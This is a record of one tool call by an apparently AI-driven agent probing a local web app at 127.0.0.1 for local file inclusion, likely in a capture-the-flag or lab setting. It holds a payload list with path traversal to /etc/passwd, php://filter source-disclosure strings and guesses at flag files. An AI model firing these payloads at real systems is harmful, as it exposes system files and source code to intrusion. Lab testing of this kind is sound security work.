# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":3000,"max-requests":16,"timeout":10,"url":"http://127.0.0.1:33003/private.php?file={{params(f)}}","variables":{"f":["../index.php","index.php","../login.php","/etc/passwd","../../../../etc/passwd","php://filter/convert.base64-encode/resource=../index.php","php://filter/convert.base64-encode/resource=../private.php","private.php","../private.php","flag","../flag","../flag.txt","./flag.txt","/flag.txt","home.php","?file=../private.php"]}},"identifier":"lfi_probe_private"}
```

